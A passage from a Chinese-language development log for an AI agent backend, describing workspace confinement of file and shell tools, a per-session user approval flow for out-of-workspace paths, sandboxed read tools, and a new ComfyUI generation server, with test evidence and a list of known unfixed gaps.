* **`fs` 也拿到 `MCP_ASK_BACKEND_URL`**（本轮新加，`test_modes.py` 里两条断言随之从"只有根"改成
  "根 + 通道"）：越界写要经 `POST /internal/questions` 申请，没这个 URL 就是 fail closed。子进程本来也
  继承后端环境，显式钉进快照是为了"排查为什么被拒"时一眼可见。
* **`fs` 的 `requestTimeoutMs` 60_000 → 600_000**：越界写现在可能停下来等人点头（阶梯 后端 TTL 300s
  < fs 的询问 HTTP 超时 540s < 600s）；给 60s 会把正在思考的用户直接判死（与 shell 那条同源）。
* `.mcp.json` 因此**随 workspace 变化**；"内容逐字节相同就不动文件"那条逻辑原样保留（同一 workspace
  再渲染一次仍不动 mtime，换 workspace 才写）。

### 0.20.4 越界 → 申请权限（**本会话记住**，内存、随会话关闭失效）

1. **`POST /internal/questions` 增加可选 `grant: {kind:"outside_path", path}`**；`/agent/{sid}/answer`
   收到答案是「允许」（`GRANT_ALLOW_LABEL = "允许"`，只看 labels，自定义答案与超时都不算）时，把该
   `question_id` 对应的 `path` 记进**这个 sid 的 grants 列表**（`Runtime.grants`，内存字典）。
   问题表本身（`questions.py`，契约 §3.3）**一行没改**——grant 用 `Runtime._question_grants` 侧表
   跟着 question_id 走，答完就 `pop`（一问最多授权一次）。未知 `kind` 只记日志、不授权。
2. **`GET /internal/grants`**（loopback-only，与 `/internal/questions` 同一套活跃 turn 归属）→
   `{"grants": [...], "session_id": <sid|null>}`。三种答案，各有理由：
   * 没有活跃 turn → **409 `no active turn`**（与 `/internal/questions` 一致：大声报错，不是悄悄空表）；
   * 恰好一个会话在 stream → 它的 grants（MCP 子进程不带 session id，这是唯一能诚实归属的情形）；
   * 两个及以上在 stream → **空列表 + 一条 warning**。授权是**按会话**的，猜或取并集等于把 A 会话
     批准的东西给 B 会话；"说不清是谁在问"时安全的答案是"再问一次用户"。
3. **`fs_server.resolve_target` 越界时**：先 `GET /internal/grants`，目标落在任一已授权路径之下
   （`is_relative_to`）→ 直接放行；否则 `POST /internal/questions`
   （`header="访问工作目录外的路径？"`、`question` = 操作 + 目标路径 + 当前工作目录、`options=[{"label":"允许"},{"label":"拒绝"}]`、
   `allow_custom=false`、`grant={kind:"outside_path", path:<该路径>}`）；答「允许」→ 放行；
   拒绝 / 超时 / 没有 `MCP_ASK_BACKEND_URL` → **`fs_outside_root`**（错误码不变，message 改成
   "未获授权：…而用户没有批准这次越界访问（拒绝、超时或没有确认通道）"）。
   * **授权粒度 = 被请求的那个路径本身**（最小权限）：同一目标再写一次直接放行，换一个目标要再问一次。
   * **写操作只有在 permission=write/full 时才会走到这里**：read 档根本不挂 `fs` 服务器，所以只读档
     天然没有落盘能力，也不需要在这里判档位（这条写在 `fs_server.py` 的注释里）。
4. **`shell_server.resolve_cwd`** 走同一套（同名函数：`granted_paths` / `_covered_by_grant` /
   `request_outside_cwd`），越界未获批准仍是 `shell_cwd_outside`。**但 `shell_run` 的命令本身无法做
   路径级约束**（它就是想跑什么跑什么）：shell 侧的边界只有两条 —— ① 只有 `permission=full` 才挂这个
   server（现状已如此）；② `cwd` 必须解析在工作目录内、出界要人点头。命令能碰什么靠**白名单 + 逐条人工
   确认**，不靠路径拦截——这条写进了 `shell_server.py` 的模块 docstring 与 `_SHELL_PROMPT`。
5. **能力仍按 permission 档**：授权只解锁"已经挂在你面前的那些工具"。批准记录本身不带权限判定——
   read 档没有 fs/shell 可解锁，write 档批的是 fs 读写，full 档才可能有 shell 执行。
6. **授权随会话关闭失效**：`Runtime._on_session_closed`（`registry.close()` / 回收器都走它）里
   `grants.pop(sid)`。**不做永久授权**。

### 0.20.5 `GET /fs/browse?path=<abs|空>`（服务端目录浏览器）

返回 `{"path": <abs|null>, "parent": <abs|null>, "entries": [{"name","path","is_dir":true}]}`：

* 空 `path` → 根：Windows 列出**存在的盘符**（`C:\`…），POSIX 是 `["/"]`，此时 `path`/`parent` 都为 `null`；
* **只列目录**，文件在返回前就被滤掉（它不能用来读数据）；`parent` 在根上为 `null`（`Path.parent == self`）；
* **不受 workspace 限制**——它就是"选目录"用的，必须能到处看；
* 错误码：相对路径 → **422** `path must be an absolute path, got '…'`；不存在 / 是文件 → **404** `not a directory: <abs>`；列不动（权限）→ **403**；
* 是普通端点（不像 `/internal/*` 那样只收 loopback），前端直接调。

### 0.20.6 证据（2026-12-23，本机）

* `cd backend && NO_PROXY=10.138.50.151,127.0.0.1,localhost python -m pytest` → **678 passed**
  （基线 646 + 新增 32：新文件 `tests/test_workspace.py` 29 条 + `tests/test_shell_guard.py` 3 条
  ——shell 的 cwd 越界同样走申请：已批准放行 / 允许 / 拒绝）。`.mcp.json`/mode 那 6 条旧测试随
  签名与 env 变更同步改写（`test_modes.py`：4 个 factory + `_write_mode` 的 `prepare` 各加一个
  `workspace` 形参；两条 `fs.env` 断言改成"根 + MCP_ASK_BACKEND_URL"）。
* `python scripts/verify_workspace.py`（真机：`AGENT_MODE=fake`、独立 `SESSION_DIR`/`MCP_CONFIG_PATH`、
  `SHELL_ALLOW_PREFIXES` 默认、随机端口；fs 是真子进程 + 真 MCP stdio 帧）→ **ALL PASS / 退出码 0**：

```
[PASS] 1a. /state.workspace == A          [PASS] 1b. /sessions 该行 workspace == A
[PASS] 2a. 换 workspace 是 409             [PASS] 2b. detail 说明 workspace 在会话内固定
[PASS] 3a. .mcp.json 的 FS_WRITE_ROOT == A [PASS] 3b. 越界申请通道也写进了快照（MCP_ASK_BACKEND_URL）
[PASS] 4a. 写 A 内成功（工作目录内）        [PASS] 4b. 写 A 内不弹任何问题
[PASS] 4c. 越界写：答「允许」→ 真的写进去了 [PASS] 4d. 问题帧形状对（header/options/allow_custom/grant）
[PASS] 4e. 批准过之后第二次写同一目标：直接放行（本会话记住）
[PASS] 4f. 答「拒绝」→ fs_outside_root（未获授权）且一个字节都没写
[PASS] 5a. /fs/browse 200                  [PASS] 5b. 列出 A 的子目录、不含 a-file.txt
[PASS] 5c. parent 指向上一级               [PASS] 5d. 空 path 列根（C:\ D:\ E:\）
```

* **真实 question 帧**（fs 越界写时 fs_server 发出去的那个 body，原文）：

```json
{"header": "访问工作目录外的路径？",
 "question": "写入工作目录之外的路径：C:\\…\\outside-b\\allowed.txt（本会话的工作目录是 C:\\…\\workspace-a）。请求来自工具参数 path='…\\outside-b\\allowed.txt'。允许后本会话内记住这个路径。",
 "options": [{"label": "允许"}, {"label": "拒绝"}],
 "multi_select": false, "allow_custom": false,
 "grant": {"kind": "outside_path", "path": "C:\\…\\outside-b\\allowed.txt"}}
```

* **答「拒绝」时的返回**（原文）：

```json
{"ok": false, "error": {"code": "fs_outside_root",
 "message": "未获授权：'C:\\\\…\\\\outside-b\\\\denied.txt' 解析为 C:\\…\\outside-b\\denied.txt，在工作目录 C:\\…\\workspace-a 之外，而用户没有批准这次越界访问（拒绝、超时或没有确认通道）。不要换写法重试同一条；请如实告诉用户这个路径需要他批准。"}}
```

  且 `denied.txt` 事后**不存在**（拒绝时一个字节都没落盘）。
* 真机 `/sessions` 行（workspace 字段原文）：`{"session_id":"s-54dd826f","permission":"write",
  "workspace":"C:\\…\\run-40ef425e\\workspace-a",…}`；`/fs/browse?path=<A>` 返回
  `{"path":"C:\\…\\workspace-a","parent":"C:\\…\\run-40ef425e","entries":[{"name":"sub-one",…},{"name":"sub-two",…}]}`
  （`a-file.txt` 不在里面）。

### 0.20.7 本轮改动的文件 + 发现的其他窟窿（没修，报给委托方）

新增：`backend/tests/test_workspace.py`、`scripts/verify_workspace.py`、本节。
改动：`backend/app/{session_store,sessions,mcp_config,main,modes}.py`、
`backend/mcp/{fs_server,shell_server}.py`、`backend/tests/{test_modes,test_shell_guard}.py`。
未触碰：`frontend/**`、`docs/sse-contract.md`、`docs/plan-ui.md`、`README.md`、`CURRENT_MEMORY.md`、
`backend/.env`、`backend/plugins/**`、`backend/app/tools/**`、`backend/cordis/**`、`backend/app/questions.py`。

**已发现、本轮未修的其它窟窿（按委托方要求报回，不在这一版动手）**：

1. **读类工具越界**（本节 §0.20.1，已知限制，最大的一条）。
2. **子智能体会话的 cwd 仍是仓库根**：`_create_child_session()` → `_spawn_session(persist=False)` 没带
   workspace，而 `AgentsManager` 的 factory 签名不收它。子智能体的 `read/ls/grep/find` 因此以**仓库根**
   为 cwd（它们本来就只读、且 SDK 读工具不做 cwd 校验，所以这条更接近"不一致"而非"越权"）。修它要动
   `backend/app/agents.py`（本轮边界外）。
3. **`GET /messages` / 读历史 transcript 的那条 `_spawn_session` 仍用 `settings.cwd`**：为保持历史会话
   行为不变故意没动。
4. **`/fs/browse` 不做任何限制**：它是普通端点、能列任意目录。前端是本机回环所以现在没问题；一旦后端
   被暴露到非回环地址，这个端点就是"任意目录枚举"。要收紧就把它与 `/internal/*` 一样加 loopback 判定
   （但那会和 CORS 里的 `localhost:5173` 开发形态冲突，需要一并决定）。
5. **`.mcp.json` 是"最后一台会话赢了"的共享快照**：两个不同 workspace 的会话并发创建时，谁的
   `prepare_mcp` 后跑谁的内容落盘（`Session.create` 的快照仍受 create 锁保护，所以**不会**挂错 server；
   但磁盘上那份文件只反映最后写的那台）。与 §0.19 的 mode 情况同源，本轮只是把"会随 workspace 变"这一
   点补上。真要根治得让每个会话有自己的 `MCP_CONFIG_PATH`/cwd 副本（sdk-notes §24 的形状限制）。

---

## 0.21 读也管起来：SDK 的 read/ls/grep/find 摘掉，读写都走 `fs`（关掉 §0.20.1）

§0.20.1 留下的最大一条已知限制就是"**SDK 自带的 read/ls/grep/find 不受 workspace 约束**"。用户一句
「**1 也管起来**」把这条关掉：现在**读**和**写**是同一把尺子，同一个 `fs` 服务器、同一套越界申请流程。

### 0.21.1 `backend/mcp/fs_server.py`：4 个只读工具 + `FS_ALLOW_WRITE`

| 工具 | 参数 | 返回 |
|---|---|---|
| `fs_read` | `{path, offset?:int, limit?:int}`（offset/limit 按**行**，offset 从 1 起） | `{ok, path, content, lines, offset, returned, truncated}` —— `lines` 是**文件总行数**，`truncated` = 这次只拿到其中一段 |
| `fs_ls` | `{path?}`（省略 = 工作目录根） | `{ok, path, entries:[{name,is_dir,size?}], truncated}` —— **子目录也在 entries 里**，模型才知道能进哪 |
| `fs_grep` | `{pattern, path?, glob?, max_results?}` | `{ok, path, matches:[{path,line,text}], truncated, files_searched, skipped}` |
| `fs_find` | `{name_glob\|pattern, path?, max_results?}` | `{ok, path, matches:[路径...], truncated, files_searched, skipped}` |

* **纯 Python 实现**，不依赖系统 grep（Windows 上也没有可依赖的那个 grep）。正则在 `re.compile`
  里崩了就 `fs_bad_args`（写清是哪一段不合法），不猜、不退化成正文字面量。
* **上限一律"明确报错"而不是静默截断**：单文件 1MB → `fs_too_large`（读半截的文本会让模型以为
  文件就这么大）；含 NUL 字节 / 非 UTF-8 → `fs_binary`。目录条目上限 500、grep/find 默认 200 条
  （`max_results` 可调到 1000）、遍历深度 8 层、访问文件数 20000 —— 到顶时 `truncated=true`。
* grep/find 的遍历**不跟符号链接目录走**（`os.walk(followlinks=False)`），并对每个候选文件
  `resolve()` 后再判一次：**解析后落在根外的文件直接跳过并计入 `skipped`**（读它等于读根外，
  这种"顺手越界"不弹问题、也不算匹配）。与 `fs_read` 的软链判定同源。
* **`FS_ALLOW_WRITE`**（`mcp_config` 注入）：为真时 `tools/list` 才含 `fs_write`/`fs_edit`；**缺失 = 关**
  （fail closed）。而且**不只**清单：`call_tool` 也拦（关闭时 `fs_write`/`fs_edit` 直接 `fs_bad_args`，
  "模型猜一个工具名就能绕过 read 档"这条路被堵死）。同一个 `fs` server 因此能服务 read/write/full 三档。
* **越界规则与写完全一致**（复用同一个 `resolve_target`，只多两个开关：`default_root=True` 让省略的
  `path` = 工作目录根、`allow_root=True` 允许目标就是根本身）：`GET /internal/grants` 命中 → 放行；
  否则 `POST /internal/questions`（`header="访问工作目录外的路径？"`，`question` 写明**读操作 + 目标
  路径**，`options=[允许,拒绝]`，`allow_custom=false`，`grant:{kind:"outside_path",path}`）；答「允许」
  → 本会话记住并执行；拒绝 / 超时 / 没有 `MCP_ASK_BACKEND_URL` → `fs_outside_root`（message 写
  「未获授权」）。**`fs_write`/`fs_edit` 的行为一个字没改。**
* 新增两个错误码：`fs_binary`（不是文本）、`fs_not_a_directory`（把文件当目录列）。

### 0.21.2 工具面切换：`read,ls,grep,find,mcp` → 只有 `mcp`

* `modes.WORK_TOOLS = ("mcp",)`（work 与 outbound 共用）：**SDK 自带的四个读工具全部摘掉**。留着它们
  等于留一条绕过 workspace 的路 —— 门控在工具面，不在提示词。
* `mcp_config`：`fs` 现在在 work/outbound 的**三档 permission 下都挂**（原来只有 write/full）；
  `FS_ALLOW_WRITE` = `"1"` 仅当 permission ∈ {write, full}，read 档写死 `"0"`（写死而不是省略：
  "这台会话能不能写"要在 `.mcp.json` 快照里可查，也不受后端环境里恰好有个同名变量影响）。
  `FS_WRITE_ROOT` 仍 = 本会话 workspace；`MCP_ASK_BACKEND_URL` 照旧。
* `modes.with_permission` 改成**从模式基线重算**（不再在传入的 spec 上累加）：read 档 = 基线 + `fs` +
  `_READ_PROMPT`；write = 基线 + `fs` + `_WRITE_PROMPT`；full 再 + `shell`。`chat` 三档都不挂 `fs`
  （chat + write/full 依旧 422，chat + read 只有 `ask`）。
* 提示词：新增 `_FS_TOOLS`（四个工具名 + 参数形状 + 调用形状），`_WORK_PROMPT` / `_OUTBOUND_PROMPT`
  引用它；`_WRITE_PROMPT` 里那句「fs 只管写入：read/ls/grep/find 这些读工具不受工作目录约束」**删掉**
  （它现在是假话），换成「读也用这把尺子：越界同样先弹给用户、被拒同样 `fs_outside_root`；没有 SDK 的
  read/ls/grep/find，所以没有旁路」。`_CHAT_PROMPT` 一个字没动（`chat` 仍然只有 `ask`）。
* `backend/.env.example` 的 `AGENT_TOOLS=` 加了注释：这一行只服务"读历史 transcript 的临时会话"，
  **真正的工具面门控在 `modes.py`**，别把 `.env` 当唯一真源。

### 0.21.3 子智能体：走 (b) —— 不动，如实写进已知限制

`backend/app/agents.py` 与 `main._create_child_session()` **一行没改**，子会话的工具面仍是
`settings.subagent_tools = ("read","ls","grep","find")`。为什么不去挂 `mcp`：

1. **会打破"subagents never get mcp"这条设计不变量**：`mcp` 网关能到 `agents` server，子智能体
   一旦拿到 `mcp` 就能再派子智能体 —— "递归在构造上不可能"这句话立刻失效（现在是靠"子会话没有
   agent 工具"保证的）。
2. 子会话用的是**跟父会话同一份 `<cwd>/.mcp.json` 快照**，里面是父会话的 `FS_WRITE_ROOT` 与
   `MCP_ASK_BACKEND_URL`；继承这套权限等于把父会话的授权面复制出去，而不是给子会话一份自己的。
3. 代价可控：子智能体**只读**、无写工具、无 agent 工具，结果由父智能体转述。

所以本轮把它写成**已知限制**（§0.21.6），要做就单独一项：给子会话一个只含 `fs` 的
`MCP_CONFIG_PATH` 副本 + 从工具面里剔掉 `agents`。

### 0.21.4 测试

* 新文件 `backend/tests/test_fs_read.py`（**37** 条）：四个只读工具的正向（读文件 / 按行切片 /
  子目录列出 / grep 匹配与 `max_results` 截断与非法正则 / find glob 与正则）、越界矩阵（四个工具
  各自 × 已授权放行 / 弹问题后允许执行 / 拒绝 `fs_outside_root` / 无 `MCP_ASK_BACKEND_URL` 且
  **一个 HTTP 都不发**）、根内读不查 grants、根内 junction 指向根外仍要申请、`FS_ALLOW_WRITE`
  缺失与 `0/false/no/off` 只有 4 个工具 / 为 `1` 有 6 个 + schema 形状、关闭时**硬 call** `fs_write`
  也调不动，以及 `modes`/`mcp_config`/提示词面（三档都挂 `fs`、`tools == ("mcp",)`、chat 不挂 `fs`）。
* 全量：`cd backend && NO_PROXY=10.138.50.151,127.0.0.1,localhost python -m pytest`
  → **715 passed**（基线 678 + 新增 37）。旧断言按新契约改写，逐条见 §0.21.6。

### 0.21.5 证据

* `python scripts/verify_fs_read.py`（真 `fs_server.py` 子进程 + 真 MCP stdio 帧 + 假后端
  `/internal/grants` `/internal/questions`）→ **全部 PASS，退出码 0**：根内 4 个工具直接成功且
  **一个问题都不弹**；根外 `fs_read` 弹问题 → 答「拒绝」→ `fs_outside_root`（未获授权，且返回体里
  没有 `content`）；答「允许」→ 真读到内容且后端记下授权、**第二次读同一目标直接放行**；根外目录
  当 grep 起点走同一条；`FS_ALLOW_WRITE=0` 时 `tools/list` 只有 4 个、硬 call `fs_write` 被拒且
  一个字节都没写；`FS_ALLOW_WRITE=1` 时清单变 6 个。真实 question 帧原文（读操作版，与写的唯一
  差别是第一句）：

  ```json
  {"header": "访问工作目录外的路径？",
   "question": "读取工作目录之外的路径：C:\\…\\outside\\secret.txt（本会话的工作目录是 C:\\…\\root）。请求来自工具参数 path='…'。允许后本会话内记住这个路径。",
   "options": [{"label": "允许"}, {"label": "拒绝"}],
   "multi_select": false, "allow_custom": false,
   "grant": {"kind": "outside_path", "path": "C:\\…\\outside\\secret.txt"}}
  ```

* **真模型 + 真后端**（`AGENT_MODE=real` / `provider=local` / `qwen3.8-27b`，独立 `SESSION_DIR`、
  随机端口、`MCP_ASK_BACKEND_URL` = 该后端的 loopback 地址、
  `NO_PROXY=10.138.50.151,127.0.0.1,localhost`），`permission=read`、workspace 省略 = 仓库根。
  **工具帧原文**（第 1 轮：让它读工作目录**外**的 `C:\…\Desktop\demo\HELP.md`）：

  ```json
  {"event":"tool_start","data":{"id":"chatcmpl-tool-a34b2650f5b6f662","name":"mcp",
   "args":{"action":"call","server":"fs","name":"fs_read",
           "arguments":{"path":"C:/Users/…/Desktop/demo/HELP.md"}}}}
  {"event":"question","data":{"question_id":"q-5f53dd","header":"访问工作目录外的路径？",
   "question":"读取工作目录之外的路径：C:\\…\\Desktop\\demo\\HELP.md（本会话的工作目录是 C:\\…\\super agent）。…",
   "options":[{"label":"允许","description":null},{"label":"拒绝","description":null}],
   "multi_select":false,"allow_custom":false}}
  ```

  `POST /agent/{sid}/answer` 答「拒绝」→ `200 {"ok":true,…,"labels":["拒绝"]}` → `tool_end`：

  ```json
  {"event":"tool_end","data":{"id":"chatcmpl-tool-a34b2650f5b6f662","name":"mcp","is_error":true,
   "preview":"{\"ok\": false, \"error\": {\"code\": \"fs_outside_root\", \"message\": \"未获授权：… 在工作目录 C:\\\\…\\\\super agent 之外，而用户没有批准这次越界访问（拒绝、超时或没有确认通道）。…\"}}"}}
  ```

  第 2 轮（同一会话）读**工作目录内**的文件 → `tool_end` `is_error:false`、
  `{"ok": true, "path": "docs/…txt", "content": "…", "lines": 1, …}`；第 3 轮再读根外那个文件、
  这次答「允许」→ `200`，`tool_end` 拿到真实内容（`lines: 27, returned: 5, truncated: true`）。
  会话 `/state`：`{"permission":"read","workspace":"C:\\…\\super agent","tools":["mcp"],
  "mcp_servers":["ask","agents","cordis","search","fs"]}`；`.mcp.json` 的
  `fs.env = {"FS_WRITE_ROOT":"C:\\…\\super agent","MCP_ASK_BACKEND_URL":"http://127.0.0.1:<port>",
  "FS_ALLOW_WRITE":"0"}` —— read 档连写工具都看不到。

### 0.21.6 本轮改动的文件 / 按新契约改掉的旧断言 / 已知限制

新增：`backend/tests/test_fs_read.py`、`scripts/verify_fs_read.py`、本节。
改动：`backend/mcp/fs_server.py`、`backend/app/{modes.py,mcp_config.py}`、`backend/.env.example`、
`backend/tests/{test_modes,test_mcp_config,test_fs_guard,test_workspace}.py`。
**未触碰**：`frontend/**`、`docs/sse-contract.md`、`references`、`README.md`、`CURRENT_MEMORY.md`、
`backend/.env`、`backend/plugins/**`、`backend/app/tools/**`、`backend/cordis/**`
（`backend/app/agents.py` 也一行没改，见 §0.21.3）。

**改掉的旧断言（逐条）**：

| 文件 | 旧断言 | 新断言 |
|---|---|---|
| `test_modes.py` | `work.tools == ("read","ls","grep","find","mcp")` | `("mcp",)` |
| `test_modes.py` | `outbound.mcp_servers == work.mcp_servers + ("voice",)` | `("ask","agents","cordis","search","voice","fs")` |
| `test_modes.py` | 循环里 `assert FS_SERVER not in spec.mcp_servers` | work/outbound 的 read 档**要**挂 `fs`；chat 不挂 |
| `test_modes.py` | `render(mode="work")` 是 4 个 server（`test_render_filters_servers_per_mode…`、`test_render_without_mode_stays_backward_compatible`） | 5 个（多 `fs`） |
| `test_modes.py` | `test_write_renders_the_requested_mode`：outbound 5 个 server | 6 个（多 `fs`） |
| `test_modes.py` | `test_stream_accepts_the_three_modes…` 的 `expected` 表 | work/outbound 各多一个 `fs` |
| `test_modes.py` | `test_stream_omitted_mode_defaults_to_work` 的 `mcp_servers` | 多一个 `fs` |
| `test_modes.py` | `test_create_lock_keeps_config_and_create_atomic`：outbound 的 `mcp_servers` | 多一个 `fs` |
| `test_modes.py` | `test_render_appends_fs_only_for_write_and_pins_the_root`：`assert "fs" not in read` + `fs.env` 两项 | read 也挂 `fs`（`FS_ALLOW_WRITE=0`）；write 的 `fs.env` 三项（多 `FS_ALLOW_WRITE=1`） |
| `test_modes.py` | `test_render_without_permission_stays_read_only`：`assert "fs" not in …` | `fs.env.FS_ALLOW_WRITE == "0"` |
| `test_modes.py` | `test_stream_permission_write_mounts_fs_and_read_does_not`：read 档 `"fs" not in …` | read 档有 `fs` 且 `FS_ALLOW_WRITE=0`；write 档 `=1` |
| `test_modes.py` | `test_stream_omitted_permission_defaults_to_read`：`"fs" not in …` | `FS_ALLOW_WRITE == "0"` |
| `test_modes.py` | `test_switching_permission_on_a_live_session_is_409`：`"fs" not in state` | 磁盘 `.mcp.json` 的 `FS_ALLOW_WRITE` 仍是 `0` |
| `test_modes.py` | `test_render_full_pins_the_root_and_the_confirmation_channel`：`fs.env` 两项 | 三项（多 `FS_ALLOW_WRITE=1`） |
| `test_mcp_config.py` | `EXPECTED_TIMEOUTS` / `EXPECTED_ARGS` 里没有 `fs` | 补上 `fs`（600_000 / `backend/mcp/fs_server.py`） |
| `test_mcp_config.py` | `render(mode="work")` / `render(mode="outbound")` 的 server 清单 | 各多一个 `fs` |
| `test_fs_guard.py` | `tools/list == {"fs_write","fs_edit"}`（两处，含 stdio 往返那条） | autouse fixture 置 `FS_ALLOW_WRITE=1` 后为 6 个工具 |
| `test_workspace.py` | `install_backend` 与"无确认通道"那条没开写工具 | 显式 `FS_ALLOW_WRITE=1`（这些用例调的是 `fs_write`/`fs_edit`） |
| `test_workspace.py` | `test_write_prompt_does_not_claim_reads_are_blocked`：`assert "读工具不受工作目录约束" in prompt` | `assert … not in prompt` + `assert "读也用这把尺子" in prompt` |

**已知限制（本轮发现 / 仍未修，报给委托方）**：

1. **子智能体仍用 SDK 内建 `read/ls/grep/find`，不受 workspace 约束**（§0.21.3 的取舍）。它们的
   cwd 还是仓库根（与 §0.20.7 第 2 条同一条），所以主会话被管住、子会话仍能读任意路径。
2. **⚠️ workspace ≠ 仓库根时 `mcp` 工具整个掉线（§0.20 的真实窟窿，本轮真机新发现）**：SDK 在
   `Session.create(cwd=workspace)` 时读的是 **`<cwd>/.mcp.json`**，而后端只把快照写在
   `MCP_CONFIG_PATH`（默认**仓库根**）。实测（真模型、真 SDK）：
   `cwd=仓库根 → session.tools() == ['mcp']`；`cwd=<自定义 workspace> → session.tools() == []`。
   即**任何带自定义 workspace 的会话，fs/ask/agents/cordis/search 全都不在场**。§0.20 之前只是
   "少了 mcp 但 read/ls/grep/find 还在"，现在读工具都走 fs，**这类会话会一个工具都没有**（现象是
   模型只回文本、不调工具）。修法要么每会话写 `<workspace>/.mcp.json`（往用户目录写文件，需拍板），
   要么每会话一个 cwd 副本；不在本轮边界内。
3. **`backend/app/main.py` 两处注释已过期**（不在本轮可改范围）：`/agent/{sid}/answer` 上那句
   "only write/full mount the fs server … a read-tier session has nothing to unlock"，以及
   `_create_child_session` 的 docstring 里"子智能体的只读工具集是 SDK 的四个"。逻辑没坏，只是话不对。
4. **`fs_grep` 对"根内符号链接文件指向根外"是静默跳过**（计入 `skipped`）而不弹问题：一次遍历可能
   几百个，逐个问人不可用。`fs_read` 直接点名那个路径时仍会走申请。

## 0.22 ComfyUI 生图 / 视频：`comfy` MCP server + `GET /media` + 异步作业

用户拍板的四条（本轮边界与实现都按它们定）：①**先文生图，再 i2v / r2v**；②**异步作业**
（提交即返 `job_id`，另一个工具轮询 —— 视频 quality 档实测 21 分钟，远超 requestTimeoutMs）；
③产物**落在 workspace 的 `comfy_out/`** + 后端 `GET /media/...`，对话里可直接预览；
④**work / outbound 的三档权限（read / write / full）都挂 comfy**（chat 不挂）。

### 0.22.1 交付物

| 文件 | 作用 |
|---|---|
| `backend/mcp/comfy_server.py`（新） | stdlib NDJSON MCP server（同 `fs_server` 形状）：`comfy_status` / `comfy_generate_image` / `comfy_generate_video` / `comfy_job` / `comfy_cancel`；错误一律 `isError:true` + `{ok:false,error:{code,message}}` |
| `backend/mcp/comfy_workflows/*.json`（新） | 四份**纯 ComfyUI API graph**（`zimage_t2i` / `h3_i2v_balanced` / `h3_r2v_quality` / `h3_r2v_fast`）+ `README.md`（来源、替换清单、可注入字段表） |
| `backend/app/modes.py` | `COMFY_SERVER = "comfy"`；`with_permission` 三档都挂它（**排在 `fs` 前面**，`fs` 仍是权限档追加的最后一个、full 由 `shell` 收尾）；`_COMFY_TOOLS` 提示词段 |
| `backend/app/mcp_config.py` | `SERVERS` 里加 `comfy`（600_000ms）；`render_mcp_config(..., session_id=…)` 新参数；`_server_env` 注入 `COMFYUI_BASE_URL` / `COMFYUI_API_KEY`（空则不写这个键） / `COMFY_SESSION_ID` / `COMFY_OUT_ROOT` / `COMFY_WORKSPACE` |
| `backend/app/main.py` | `_write_mcp_config(..., session_id=…)`；`_create_session` 在建会话那一刻重写带 sid 的快照；`GET /media/{session_id}/{path:path}`；`MEDIA_TYPES` |
| `backend/tests/test_comfy.py`（新） | 32 条，**全程不联网**（`_send` 换成内存里的假 ComfyUI；"不可达"那组走真 `_send` + `urlopen` 抛 `URLError`） |
| `scripts/verify_comfy.py`（新） | 真机验收：`--skip-video` / `--check-models` / `--keep-running` |
| `backend/.env.example` | 追加 `COMFYUI_BASE_URL` / `COMFYUI_API_KEY` 一节（**不含真 key**） |

### 0.22.2 工具语义（模型靠这段知道怎么用）

| 工具 | 参数 | 行为 |
|---|---|---|
| `comfy_status` | `{}` | `/system_stats` + `/queue` -> `{ok,reachable,version,vram_free_gb,vram_total_gb,device,queue_running,queue_pending,running_job_ids}`；连不上 -> `comfy_unreachable` |
| `comfy_generate_image` | `{prompt, negative?, width?, height?, steps?, seed?, wait_seconds?}` | Z-image Turbo；默认 1344×768 / 8 步 / cfg 1 / euler+simple；**width/height 必须是 16 的倍数**（否则 `comfy_bad_args`）；`wait_seconds` 默认 **180**，等不到就回 `{ok:true, job_id, status:"queued"|"running"}` |
| `comfy_generate_video` | `{kind, prompt, image_path, tier?, length?, seed?, wait_seconds?}` | `kind=i2v`（tier 只有 `balanced`）/ `kind=r2v`（`fast` 默认、`quality` 20 步）；`image_path` 必填且必须在 workspace 内（越界 `comfy_outside_root`）；先 `POST /upload/image` 再 `POST /prompt`；**`wait_seconds` 默认 0（提交即返回）** |
| `comfy_job` | `{job_id}` | 状态源是 ComfyUI 的 `/history` 与 `/queue`（进程重启后照样能查）-> `{ok,job_id,status:queued|running|done|error,outputs?,error?}`；`done` 时把产物从 `/view` 下载进 `<workspace>/comfy_out/`，`outputs[].url = /media/<sid>/comfy_out/<file>`；`error` 时 `error.code=comfy_job_failed` |
| `comfy_cancel` | `{job_id}` | 排队中 -> `POST /queue {"delete":[id]}`（立即生效）；正在跑 -> `POST /interrupt`（**要等下一个采样检查点**）；回 `{cancelled, still_queued, delete_sent, interrupt_sent, note?}` |

**prompt 就是交给模型的原文**（不做 H3 分段校验 —— 那是 DSH studio 的门，本仓库不管），工具描述里
写清了"视频 prompt 要写清画面内容/动作/镜头"。提示词段里也写了**用户没要求时不要生图**。

### 0.22.3 四张图：来源与替换（真机 `/object_info` 逐项复核，`--check-models` 可复跑）

| 文件 | 来源 | 替换 / 改写 |
|---|---|---|
| `zimage_t2i.json` | `ComfyUI-使用与踩坑交接.md` §5.1 的已验证 workflow | `prompt`/`negative`/`width`/`height`/`seed`/`steps`/`filename_prefix` 变成可注入；权重名照抄（`z_image_turbo_bf16` / `qwen_3_4b` / `ae`） |
| `h3_i2v_balanced.json` | 改编自 dsh-short-video-studio `workflows/minimax-h3-i2v-balanced.json` | VAE `minimax_h3_video_vae_fp16` -> **`…_int8_convrot`**（服务器没有 fp16）；LoRA `…_768p_comfyui_bf16` -> **`minimax_h3_fl2v_turbo_8step_v1.0_comfyui_bf16`**（没有带 `_768p_` 的）；`$assets.*` / `["$model",0]` 哨兵 -> 真实文件名与真实连线（LoRA 用 `LoraLoaderModelOnly`(1a)，与插件 `resolveModel` 同构）；**删掉 node 24 `OpenH3SaveRefinedLatent`**（Open-H3 节点包服务器没装，`/object_info` 无此类）；首帧 = `LoadImage(5b)` -> `ImageScale(5a,lanczos,w,h)` -> `first_frame` |
| `h3_r2v_quality.json` | 改编自 `…-ref2v-quality.json` | VAE 同上替换；参考图注入到 `MiniMaxH3ReferenceToVideo` 的 **`ref_images.ref_image_0`**（COMFY_AUTOGROW_V3 逐项输入名，与插件 `ref_images.ref_image_${i}` 一致）；20 步 `res_multistep`/`simple`、无 LoRA |
| `h3_r2v_fast.json` | 改编自 `…-ref2v-fast.json` | 同上 + `1a` LoRA `minimax_h3_ref2v_turbo_4step_v0.1_comfyui_bf16`、4 步、832×480 |

**lengthGrid 约束**：两张 H3 图都是 `lengthGrid = [17, 5]` -> 合法采样帧数 = `17k + 5`
（`124 = 17×7 + 5`，正好是 5s@24fps）。非网格值**向上吸附**到网格（与插件 `snapLengthToGrid`
同一算法），吸附后 > `maxDurationFrames = 310` 的（上限内最大合法是 **294**）或参数本身 > 310 ->
